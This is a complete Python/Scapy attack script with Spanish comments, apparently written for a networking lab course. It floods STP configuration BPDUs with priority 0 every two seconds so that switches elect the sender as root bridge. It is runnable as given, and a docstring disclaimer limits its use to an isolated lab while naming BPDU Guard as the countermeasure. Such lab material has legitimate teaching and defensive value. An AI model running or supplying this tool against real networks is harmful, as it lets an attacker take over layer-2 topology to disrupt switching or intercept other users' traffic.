#!/usr/bin/env python3
"""
stp_root.py — STP Root Bridge Claim Attack
==========================================
Envía BPDUs de Configuración STP con priority=0, reclamando
ser el Root Bridge con el Bridge ID más bajo posible.

Mecanismo:
  - STP elige Root Bridge por menor Bridge ID (priority + MAC)
  - Priority 0 < cualquier valor por defecto (32768) o root primary (4096)
  - Switch receptor converge la topología con el atacante como raíz
  - Cadencia: 1 BPDU cada 2s (hello interval estándar STP)
  - Nota: envía BPDUs IEEE 802.1D — afecta VLAN 1 en PVST+
    La contramedida (BPDU Guard) funciona para cualquier BPDU.

Autor     : Julio Pujols — Matrícula: 20250692
Red       : 192.168.92.0/24
Requisitos: Python 3.6+ | Scapy >= 2.4.0 | root/sudo
[LAB]     : Uso exclusivo en entorno de laboratorio aislado.
"""

import argparse
import signal
import sys
import time

from scapy.all import conf, get_if_hwaddr, sendp
from scapy.layers.l2 import LLC, Dot3, STP

STP_MULTICAST = "01:80:c2:00:00:00"
_stats = {"sent": 0, "t0": 0.0}


def _sigint(sig, frame):
    t = time.time() - _stats["t0"]
    print(f"\n[!] Detenido — {_stats['sent']} BPDUs en {t:.1f}s")
    sys.exit(0)


def _build_bpdu(src_mac: str):
    """
    Configuration BPDU con Bridge ID = 0:src_mac.
    rootid=0  → Root Priority = 0 (más bajo posible)
    bridgeid=0 → Bridge Priority = 0 (somos el root)
    pathcost=0 → acceso directo al root (sin saltos)
    """
    return (
        Dot3(src=src_mac, dst=STP_MULTICAST)
        / LLC(dsap=0x42, ssap=0x42, ctrl=0x03)
        / STP(
            proto=0, version=0,
            bpdutype=0,       # Configuration BPDU
            bpduflags=0,
            rootid=0,         # Root Priority = 0
            rootmac=src_mac,
            pathcost=0,
            bridgeid=0,       # Bridge Priority = 0
            bridgemac=src_mac,
            portid=0x8001,
            age=1, maxage=20, hellotime=2, fwddelay=15,
        )
    )


def main():
    parser = argparse.ArgumentParser(
        description="STP Root Claim Attack — priority=0"
    )
    parser.add_argument("-i", "--iface", required=True,
                        help="Interfaz de red (ej: eth0)")
    parser.add_argument("-m", "--mac", default=None,
                        help="MAC de origen (default: MAC real de iface)")
    args = parser.parse_args()

    src_mac = args.mac if args.mac else get_if_hwaddr(args.iface)
    bpdu    = _build_bpdu(src_mac)

    conf.verb = 0
    signal.signal(signal.SIGINT, _sigint)

    print(f"[*] STP Root Claim | iface={args.iface}")
    print(f"    Bridge ID: priority=0 / mac={src_mac}")
    print("[*] Ctrl+C para detener\n")

    _stats["t0"] = time.time()
    while True:
        sendp(bpdu, iface=args.iface, verbose=False)
        _stats["sent"] += 1
        print(f"\r[+] BPDUs: {_stats['sent']}", end="", flush=True)
        time.sleep(2)


if __name__ == "__main__":
    main()
